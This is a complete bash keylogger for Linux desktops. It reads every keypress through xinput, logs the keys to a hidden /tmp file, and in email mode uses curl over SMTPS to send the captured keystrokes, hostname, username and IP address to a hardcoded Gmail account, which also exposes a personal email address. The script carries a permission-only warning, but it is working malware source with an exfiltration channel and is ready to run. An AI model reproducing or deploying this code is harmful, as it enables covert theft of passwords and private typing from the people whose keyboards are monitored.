#!/bin/bash

################################################################################
# SIMPLE KEYLOGGER FOR UBUNTU/LINUX
# WARNING: Use only on systems you own or have explicit permission to monitor
# Unauthorized keylogging is illegal
################################################################################

# CONFIGURATION
SAVE_MODE="desktop"                       # "desktop" = save to Desktop, "email" = send email
EMAIL="ahmedriyad10186@gmail.com"         # Email to receive keylogs (if using email mode)
SMTP_USER="ahmedriyad10186@gmail.com"     # Your Gmail address
SMTP_PASS="your-app-password"             # Your Gmail App Password (get from Google)

# Advanced settings (optional)
LOG_FILE="/tmp/.keylog.txt"               # Temporary log file location
BUFFER_SIZE=10                           # Save/send after this many keystrokes
SMTP_SERVER="smtp.gmail.com:587"          # Gmail SMTP server

################################################################################
# Function to convert keycode to character
################################################################################
keycode_to_char() {
    local code=$1
    case $code in
        # Letters
        38) echo "a" ;;
        56) echo "b" ;;
        54) echo "c" ;;
        40) echo "d" ;;
        26) echo "e" ;;
        41) echo "f" ;;
        42) echo "g" ;;
        43) echo "h" ;;
        31) echo "i" ;;
        44) echo "j" ;;
        45) echo "k" ;;
        46) echo "l" ;;
        58) echo "m" ;;
        57) echo "n" ;;
        32) echo "o" ;;
        33) echo "p" ;;
        24) echo "q" ;;
        27) echo "r" ;;
        39) echo "s" ;;
        28) echo "t" ;;
        30) echo "u" ;;
        55) echo "v" ;;
        25) echo "w" ;;
        53) echo "x" ;;
        29) echo "y" ;;
        52) echo "z" ;;
        # Numbers
        19) echo "0" ;;
        10) echo "1" ;;
        11) echo "2" ;;
        12) echo "3" ;;
        13) echo "4" ;;
        14) echo "5" ;;
        15) echo "6" ;;
        16) echo "7" ;;
        17) echo "8" ;;
        18) echo "9" ;;
        # Special keys
        65) echo "[SPACE]" ;;
        36) echo "[ENTER]" ;;
        22) echo "[BACKSPACE]" ;;
        23) echo "[TAB]" ;;
        9) echo "[ESC]" ;;
        50) echo "[SHIFT_L]" ;;
        62) echo "[SHIFT_R]" ;;
        37) echo "[CTRL_L]" ;;
        105) echo "[CTRL_R]" ;;
        64) echo "[ALT_L]" ;;
        108) echo "[ALT_R]" ;;
        119) echo "[DELETE]" ;;
        110) echo "[HOME]" ;;
        115) echo "[END]" ;;
        112) echo "[PAGE_UP]" ;;
        117) echo "[PAGE_DOWN]" ;;
        111) echo "[UP]" ;;
        116) echo "[DOWN]" ;;
        113) echo "[LEFT]" ;;
        114) echo "[RIGHT]" ;;
        # Punctuation
        20) echo "-" ;;
        21) echo "=" ;;
        34) echo "[" ;;
        35) echo "]" ;;
        47) echo ";" ;;
        48) echo "'" ;;
        51) echo "\\" ;;
        59) echo "," ;;
        60) echo "." ;;
        61) echo "/" ;;
        49) echo "\`" ;;
        # Default
        *) echo "[KEY_$code]" ;;
    esac
}

################################################################################
# Function to save to Desktop
################################################################################
save_to_desktop() {
    local content="$1"
    local timestamp=$(date '+%Y%m%d_%H%M%S')
    local desktop_file="$HOME/Desktop/keylog_$timestamp.txt"
    
    echo ""
    echo "💾 Saving to Desktop..."
    
    cat > "$desktop_file" << EOF
================================
KEYLOG REPORT
================================
Hostname: $(hostname)
User: $(whoami)
Time: $(date)
IP Address: $(hostname -I | awk '{print $1}')

Captured Keystrokes:
$content
EOF
    
    echo "✅ Saved to: $desktop_file"
    > "$LOG_FILE"
}

################################################################################
# Function to send email
################################################################################
send_email() {
    local content="$1"
    local subject="Keylog Report - $(hostname) - $(date '+%Y-%m-%d %H:%M:%S')"
    
    echo ""
    echo "📧 Sending email with captured keys..."
    
    cat <<EOF > /tmp/email_body.txt
From: $SMTP_USER
To: $EMAIL
Subject: $subject
Content-Type: text/plain; charset=UTF-8

Hostname: $(hostname)
User: $(whoami)
Time: $(date)
IP Address: $(hostname -I | awk '{print $1}')

Captured Keystrokes:
$content
EOF

    # Send using curl
    curl --url "smtps://$SMTP_SERVER" \
         --ssl-reqd \
         --mail-from "$SMTP_USER" \
         --mail-rcpt "$EMAIL" \
         --user "$SMTP_USER:$SMTP_PASS" \
         --upload-file /tmp/email_body.txt \
         2>/dev/null
    
    if [ $? -eq 0 ]; then
        echo "✅ Email sent successfully!"
    else
        echo "❌ Failed to send email, saving to Desktop instead..."
        save_to_desktop "$content"
    fi
    
    # Clean up
    rm -f /tmp/email_body.txt
    > "$LOG_FILE"
}

################################################################################
# Main keylogger function
################################################################################
start_keylogger() {
    echo "================================"
    echo "  KEYLOGGER FOR UBUNTU/LINUX"
    echo "================================"
    echo ""
    echo "⚠️  WARNING: Use only on systems you own!"
    echo ""
    
    # Check if xinput is installed
    if ! command -v xinput &> /dev/null; then
        echo "❌ Error: xinput is not installed"
        echo ""
        echo "Install it with:"
        echo "  sudo apt-get update"
        echo "  sudo apt-get install xinput"
        exit 1
    fi
    
    # Check if in X11 environment
    if [ -z "$DISPLAY" ]; then
        echo "❌ Error: Not running in X11 environment"
        echo ""
        echo "This keylogger requires a graphical desktop environment."
        echo "Make sure you're running Ubuntu Desktop (not Server)."
        exit 1
    fi
    
    # Get ALL keyboard IDs and find the best one
    echo "🔍 Searching for keyboards..."
    echo ""
    
    # List all keyboards with slave keyboard type (actual keyboards)
    keyboard_ids=$(xinput list | grep 'slave  keyboard' | sed 's/.*id=\([0-9]*\).*/\1/')
    
    if [ -z "$keyboard_ids" ]; then
        echo "❌ Error: Could not find any keyboard devices"
        echo ""
        echo "Available devices:"
        xinput list
        exit 1
    fi
    
    # Try to find the best keyboard (prefer "USB Keyboard" or just "Keyboard")
    keyboard_id=""
    for id in $keyboard_ids; do
        device_name=$(xinput list --name-only $id)
        echo "   Found: $device_name (ID: $id)"
        
        # Skip system/special keyboards
        if [[ "$device_name" == *"Power"* ]] || \
           [[ "$device_name" == *"Video"* ]] || \
           [[ "$device_name" == *"Sleep"* ]] || \
           [[ "$device_name" == *"XTEST"* ]]; then
            continue
        fi
        
        # Prefer keyboards without "Consumer" or "System Control" in name
        if [[ "$device_name" != *"Consumer"* ]] && \
           [[ "$device_name" != *"System Control"* ]]; then
            keyboard_id=$id
            break
        fi
        
        # Fallback: use first non-system keyboard
        if [ -z "$keyboard_id" ]; then
            keyboard_id=$id
        fi
    done
    
    if [ -z "$keyboard_id" ]; then
        echo "❌ Error: Could not find suitable keyboard"
        exit 1
    fi
    
    echo ""
    keyboard_name=$(xinput list --name-only $keyboard_id)
    echo "✅ Using keyboard: $keyboard_name (ID: $keyboard_id)"
    echo "📁 Log file: $LOG_FILE"
    
    if [ "$SAVE_MODE" = "email" ]; then
        echo "📧 Mode: Email to $EMAIL"
    else
        echo "💾 Mode: Save to Desktop"
    fi
    
    echo "📊 Buffer size: $BUFFER_SIZE keystrokes"
    echo ""
    echo "🔍 Monitoring keystrokes..."
    echo "   Press Ctrl+C to stop"
    echo ""
    
    # Create log file
    touch "$LOG_FILE"
    
    # Monitor keystrokes
    xinput test "$keyboard_id" | while read -r line; do
        # Extract key press events
        # xinput test output format: "key press   38" or "key release 38"
        if [[ "$line" == *"key press"* ]]; then
            keycode=$(echo "$line" | awk '{print $3}')
            char=$(keycode_to_char $keycode)
            timestamp=$(date '+%Y-%m-%d %H:%M:%S')
            echo "$timestamp - Key: $char" >> "$LOG_FILE"
            echo "$timestamp - Key: $char"
            
            # Check if buffer is full
            line_count=$(wc -l < "$LOG_FILE")
            if [ "$line_count" -ge "$BUFFER_SIZE" ]; then
                content=$(cat "$LOG_FILE")
                
                # Save based on mode
                if [ "$SAVE_MODE" = "email" ]; then
                    send_email "$content"
                else
                    save_to_desktop "$content"
                fi
            fi
        fi
    done
}

# Run the keylogger
start_keylogger
